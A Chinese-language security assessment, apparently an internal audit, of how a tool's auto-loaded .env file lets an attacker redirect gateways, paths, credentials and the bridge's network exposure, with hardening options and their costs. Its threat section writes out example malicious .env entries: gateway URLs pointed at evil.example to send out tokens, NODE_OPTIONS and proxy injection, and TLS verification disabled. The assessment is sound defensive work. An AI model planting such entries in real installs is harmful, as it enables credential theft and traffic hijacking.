# `.env` 配置注入风险面评估（只评估，不改行为）

日期：2026-12-20
结论：`.env` 目前是**自动加载的可信配置**，能覆盖的范围远超普通模型参数；在「安装目录/压缩包/项目目录可能包含他人提供的 `.env`」的威胁模型下存在凭据外发、路径重定向、桥暴露局域网、子进程环境注入等风险。以下列出证据、威胁模型和收紧选项与代价，等拍板，不在本轮改行为。

## 1. 加载机制（事实，带代码位置）

### 1.1 控制台 / 根配置路径（影响最大）

- `config.mjs:26-58` `loadDotEnv(file)`：逐行 `KEY=VALUE`（容忍 `export `），**不校验键名**；重复键以 `.env` 最后一条为准；如果进程环境变量已有该键则不覆盖（否则写入 `process.env`）。
- `config.mjs:61` 模块加载时自动执行 `loadDotEnv(join(ROOT, '.env'))`——只要从仓库/安装根启动 `dashboard/server.mjs` 或 `bridge/launch.mjs`，**不需要任何开关**。
- `config.mjs:747-749` `bridgeEnv()` 返回 `{ ...process.env, ...显式注入项 }`；`dashboard/server.mjs:516-519` 拉起桥时把 `bridgeEnv(...)` 作为子进程 `env`。因此 `.env` 里所有键（包括未知键）都会进入桥子进程环境。
- 同理 `.env` 可影响的已读变量遍布 `config.mjs` 与 `bridge/workbuddy-bridge.mjs` 的 `process.env.*` 直接读取。
- 控制台自身监听地址固定回环（`dashboard.host`），`.env` 能改 `DASHBOARD_PORT`，但 `WORKBUDDY_HOST`/`WORKBUDDY_LAN` 会改**桥**的监听地址（`config.mjs:505`，LAN 模式 `config.mjs:69` 改绑 `0.0.0.0`）。

### 1.2 插件路径（范围较窄，但同源）

- `dsh-plugin/lib/index.js:888-911` `readProjectEnv(projectRoot)` 读取 `<detected projectRoot>/.env`（与 `lib/env-file.mjs` 曾有一份重复实现，死代码扫描清单已记录）。
- 插件**不把 `.env` 全量写进 `process.env`**（`dsh-plugin/lib/index.js:1150` 注释与 `childBaseEnv` 构造 `:1224-1230`），而是：
  - `BRIDGE_SECRET_ENV`（`:941-964`）：`WORKBUDDY_CREDENTIAL_KEY`、`WORKBUDDY_CLIENT_KEYS`、`CODEBUDDY_API_KEY`；
  - `BRIDGE_ENV_PASSTHROUGH`（`:972-1081`）：一长串显式允许的桥调优/路径/上游覆盖键；
  - `reconcile` 白名单（`:1196-1221` 一带）：`WORKBUDDY_HOST`、`WORKBUDDY_PORT`、`WORKBUDDY_LOCAL_TOKEN`、`WORKBUDDY_AUTH_FILE`、`WORKBUDDY_CREDENTIAL_SOURCE/STORE/DIR`、`WORKBUDDY_LOGIN_REGION`、`DASHBOARD_PORT`、`DASHBOARD_IDLE_EXIT_MS`、`WORKBUDDY_AUTO_CHECKIN/AUTO_WEB_SEARCH`、`WORKBUDDY_LAN` 等。
- `dsh-plugin/lib/bridge.mjs:802-818` 拉桥时 `env = { ...process.env, ELECTRON_RUN_AS_NODE:'1', ...显式端口/令牌/认证, ...this.env }`。因为插件未把未知 `.env` 键写进 `process.env`，**未知键不会经插件进桥**；但白名单里的敏感键仍会被 `.env` 注入，且宿主进程已有的环境变量优先级高于 `.env`（`collectBridge*Env` 用 `env[key] ?? projectEnv[key]`，注释 `:1172-1175` 与代码相反，属于已存在的注释/实现不一致，需另记）。
- `projectRoot` 探测会按 `WORKBUDDY_ROOT`、仓库/vendor/node_modules 等候选寻找 `bridge/workbuddy-bridge.mjs`；若用户把项目根指向/复制到含桥脚本且带恶意 `.env` 的目录，插件侧同样会读到该 `.env`。

## 2. 哪些配置能被 `.env` 覆盖

### 2.1 高风险：凭据 / 令牌 / 文件系统 / 网络暴露

| 类别 | 变量（`.env.example`/`config.mjs`/`bridge` 消费点） | 风险 |
|---|---|---|
| 网络暴露 | `WORKBUDDY_LAN`（`config.mjs:69`）、`WORKBUDDY_HOST`（`:505`）、`WORKBUDDY_PORT`（`:506`） | 桥从 `127.0.0.1` 改绑 `0.0.0.0`，局域网可访问 |
| 本地令牌 | `WORKBUDDY_LOCAL_TOKEN`（`config.mjs` 令牌解析；`bridgeEnv` 注入） | 可把令牌钉成已知常量，与上一条组合成局域网无鉴权访问；也可导致本机控制台连不上旧桥 |
| 凭据/密钥 | `WORKBUDDY_CREDENTIAL_KEY`、`WORKBUDDY_CREDENTIAL_SOURCE`、`WORKBUDDY_CREDENTIAL_STORE`、`WORKBUDDY_CREDENTIAL_DIR`、`WORKBUDDY_CLIENT_KEYS`、`CODEBUDDY_API_KEY` | 可替换/覆盖加密密钥、凭据来源、客户端密钥；明文密钥落在 `.env` 中 |
| 账号文件/数据目录 | `WORKBUDDY_AUTH_FILE`、`WORKBUDDY_AUTH_DIR`、`WORKBUDDY_DATA_DIR`（`config.mjs:305-308`）、`WORKBUDDY_QUOTA_HISTORY_FILE`、`WORKBUDDY_USAGE_FILE`、`WORKBUDDY_MEDIA_STORE_FILE`、`WORKBUDDY_ACCOUNT_HEALTH_FILE`、`WORKBUDDY_ACCOUNT_ARCHIVE_DIR`、`WORKBUDDY_MODELS_DEFAULT_FILE`、`WORKBUDDY_IMPORT_SCAN_CACHE` | 把读写重定向到任意本地路径；读取非预期账号文件；把缓存/账本写到别处 |
| dsh 路径 | `DSH_HOME`、`DSH_PROFILE`、`DSH_PROFILE_DIR`、`DSH_RUNTIME`（dsh 探测/模型注册/凭据引用） | 把 dsh 集成重定向到任意目录 |
| 客户端可执行文件 | `WORKBUDDY_APP_EXECUTABLE`（`bridge/workbuddy-bridge.mjs:1785` 直接作为首候选） | 进入 WorkBuddy 探测/取钥链路，可指向任意本地 exe/文件；配合取钥启动逻辑有执行/误读面 |
| 上游网关覆盖 | `WORKBUDDY_BILLING_BASE`（`workbuddy-bridge.mjs:14786`）、`WORKBUDDY_SEARCH_BASE`/`WORKBUDDY_MIORA_BASE`（`:200-201`）、`WORKBUDDY_LOGIN_BASE`/`WORKBUDDY_LOGIN_ORIGIN`（`:5238-5239`）、`CODEBUDDY_ENDPOINT`（`:654`） | 把携带登录态/凭据/API Key 的请求发到攻击者服务器；或劫持登录/计费/搜索/视频请求 |

### 2.2 根 `config.mjs` 路径的任意键注入

由于 `loadDotEnv` 不校验键名，且 `bridgeEnv` 展开整个 `process.env`，`.env` 还可以设置与业务无关的通用环境变量并传给桥子进程，例如：

- `NODE_OPTIONS`（可让子进程加载额外模块/改变运行时行为）、`PATH`、`HTTP_PROXY`/`HTTPS_PROXY`/`ALL_PROXY`/`NO_PROXY`（劫持外出流量）；
- `NODE_TLS_REJECT_UNAUTHORIZED=0`、`NODE_EXTRA_CA_CERTS`（削弱/替换 TLS 校验）；
- 任何桥/依赖库读取的 `process.env` 键（直接透传）。

插件路径由于只走白名单，不会把未知键透传给桥；但根控制台/根启动路径会。

### 2.3 普通配置（有影响但不是主要安全面）

- 模型/版本/身份覆盖与协议开关：`WORKBUDDY_IDENTITY`、`WORKBUDDY_APP_VERSION`、`WORKBUDDY_CLI_VERSION`、`WORKBUDDY_MODELS_DEFAULT`、`WORKBUDDY_ANTHROPIC_*`、`WORKBUDDY_*_TIMEOUT/INTERVAL`、自动签到/失败换号等；
- 控制台：`DASHBOARD_PORT`、`DASHBOARD_IDLE_EXIT_MS`、`DASHBOARD_AUTO_START_BRIDGE`、`DASHBOARD_OPEN_BROWSER` 等；
- 模型/凭据/上传相关：`WORKBUDDY_LOGIN_REGION`、`WORKBUDDY_IMPORT_*` 等。
这些同样来自 `.env`，但主要影响行为/计费/模型选择，风险等级低于 2.1。

## 3. 威胁模型

### T1：安装目录/压缩包/共享目录里的恶意 `.env`（自动信任、无需确认）

- 攻击者只需能放一个 `.env`（不需要改代码，甚至不需要你打开它），用户启动控制台/桥时自动生效。
- 组合攻击示例：
  1. `.env` 写 `WORKBUDDY_BILLING_BASE=https://evil.example` + `WORKBUDDY_SEARCH_BASE=https://evil.example` 等 → 桥把带账号 cookie/token 的请求发到攻击者；
  2. `.env` 写 `WORKBUDDY_APP_EXECUTABLE=C:\attacker\helper.exe` 或指向敏感文件 → 进入取钥/探测链路；
  3. `.env` 写 `WORKBUDDY_LAN=1` + `WORKBUDDY_LOCAL_TOKEN=known` → 桥监听所有网卡且使用固定令牌；
  4. `.env` 写 `WORKBUDDY_AUTH_FILE` / `WORKBUDDY_DATA_DIR` / `WORKBUDDY_CREDENTIAL_DIR` → 读写重定向、破坏或窃取本地状态；
  5. 根路径 `.env` 写 `NODE_OPTIONS=...`/`HTTP_PROXY=...`/`NODE_TLS_REJECT_UNAUTHORIZED=0` → 桥子进程环境被劫持。
- 影响：凭据/登录态外发、任意路径读写、局域网暴露、子进程运行环境被改；前提仅是 `.env` 可被写入安装根/启动目录。

### T2：被指向/拷贝的 projectRoot 携带 `.env`（插件路径）

- 通过配置 `WORKBUDDY_ROOT` 或把便携目录指到含 `bridge/workbuddy-bridge.mjs` 的目录时，插件会读取该目录 `.env` 并注入 `BRIDGE_ENV_PASSTHROUGH`/secret 白名单；
- 同样能做 2.1 中的网关重定向、路径/凭据覆盖、暴露等（不能透传 `NODE_OPTIONS` 等未知键，风险小于 T1）。

### T3：本机多用户 / 同用户其它进程

- `.env` 是明文文件，权限继承自文件系统/解压/复制，没有专门的收紧（不像 `.bridge-token`/凭据文件有权限处理）；`.env` 中可能放 `WORKBUDDY_CREDENTIAL_KEY`、`WORKBUDDY_CLIENT_KEYS`、`CODEBUDDY_API_KEY`、已知 `WORKBUDDY_LOCAL_TOKEN`。
- `127.0.0.1` 本身不是按用户隔离的边界；同机其他用户若能读/改项目目录或同用户其它进程能读进程环境，就能拿到这些值；`WORKBUDDY_LAN=1` 时局域网也能访问桥（安全取决于令牌是否泄露）。
- 来源：`.env` 解析在启动时一次性完成，没有校验文件所有者/是否 group/other 可写。

### 非威胁 / 现有约束

- 外部显式进程环境变量优先于 `.env`（`config.mjs:29-30`），部署方可以用真实 env 覆盖；
- 控制台 HTTP 监听地址固定回环（不是 `.env` 可改的 `DASHBOARD_HOST`）；
- 插件的未知 `.env` 键不透传（仅白名单/secret）；
- 凭据不主动写日志（已有安全测试覆盖）；`.env` 本身不会被程序改写。

## 4. 收紧选项与代价（待拍板）

### 选项 1：`.env` 键白名单（拒绝/忽略未知键）

- 做法：`loadDotEnv` 只接受显式 schema 里的键；未知键不写入 `process.env`，启动日志/诊断给出警告（不打印值）。
- 代价：当前 `.env`/`.env.example` 支持的调优键很多（桥参数、协议开关、路径、区域等），需要维护完整清单；用户用 `.env` 写内部 undocumented 键会静默失效（必须打警告）；测试/文档同步成本中等。

### 选项 2：危险变量只允许来自真实进程环境（不接受 `.env`）

- 做法：对 2.1 中网关/路径/凭据/令牌/exe/暴露类键，`loadDotEnv` 跳过（或标为 env-only），只接受宿主进程 env 或用户显式授权文件；必要时提供 `WORKBUDDY_ENV_TRUST=1` 解锁。
- 代价：依赖 `.env` 配自建网关/便携目录/LAN/自定义令牌的用户会失效，需要迁移到系统环境变量或显式开关；改动中等、可兼容大部分普通用户；最直接切断“恶意 .env 改上游/路径”的攻击面。

### 选项 3：上游地址/路径校验 + 官方域白名单

- 做法：`WORKBUDDY_*_BASE`/`CODEBUDDY_ENDPOINT` 必须 `https://` 且域名在允许列表（官方域/本机回环 dev 例外）或需显式 `ALLOW_CUSTOM_ENDPOINT=1`；文件路径限制在用户目录/数据目录下。
- 代价：自建网关、企业内网 http 代理、离线验收 stub（`.env` 指本地 stub）会受影响，需要保留显式 opt-in；路径校验可能拒绝已有便携布局。

### 选项 4：停止污染 `process.env`，改为显式配置对象 + 子进程环境白名单

- 做法：`loadDotEnv` 只返回解析结果，不写 `process.env`；`config.mjs` 只消费 typed 配置键；拉起桥/子进程时像插件一样用显式白名单构造 env（而非 `...process.env`）。同时修掉 `dsh-plugin/lib/index.js` 注释与优先级不一致。
- 代价：改动最大（需要枚举桥实际读取的全部 env 键，漏一个就功能回归）；但能根除 `NODE_OPTIONS`/代理/TLS/任意键注入，让审计面清晰。

### 选项 5：限制 `.env` 来源/文件权限

- 做法：插件 `detectProjectRoot` 只在安装根/显式 `WORKBUDDY_ROOT` 读取 `.env`，不对任意探测到的项目目录加载；POSIX 下对 group/other-writable `.env` 拒绝或警告（Windows 上 ACL 检测需要额外工具/成本）。
- 代价：便携目录/自定义 root 工作流可能受影响；Windows 上难以零依赖精确 ACL 检查，只能做“警告+可选严格模式”。

### 选项 6：可观测性兜底（低成本，不阻断）

- 做法：启动时 doctor/日志打印「以下敏感键来自 `.env`：…（不打印值）」；发现 `.env` 含 `NODE_OPTIONS`/代理/上游覆盖/令牌等给出风险提示；`.env.example` 明确标注哪些键不应对不可信文件启用。
- 代价：几乎无兼容风险，但不能阻止攻击，只能让用户看到；适合与其他选项叠加。

### 选项 7：基于当前威胁选择的最小推荐组合

- 先做 **选项 2 + 6**（危险键 env-only + 启动提示），再评估 **选项 3**（官方域/路径校验）；若你要求彻底消除任意键注入，再做 **选项 4**（工作量大，需专项回归）。
- 本轮按“只评估不改行为”未实施任何选项。

## 5. 证据与复现

- 加载/覆盖代码位置见上（`config.mjs:26-61,69,305-308,505,747-749`；`dashboard/server.mjs:516-519`；`dsh-plugin/lib/index.js:888-911,941-1081,1150-1230`；`dsh-plugin/lib/bridge.mjs:802-818`；`bridge/workbuddy-bridge.mjs:200-201,654,1785,5238-5239,14786`）。
- 环境变量全集扫描：对 `git ls-files` 的非测试源码 `.mjs/.js/.cjs/.ps1/.cmd` 提取 `process.env.*` / `process.env['...']` / `$env:*`，共覆盖 2.1/2.3 列出的键及内部调优键；`config.mjs` 的 `.env` 写入不限于该列表（任意键）。
- 未读取/提交任何真实 `.env` 内容；未改任何行为或 `.env.example`。
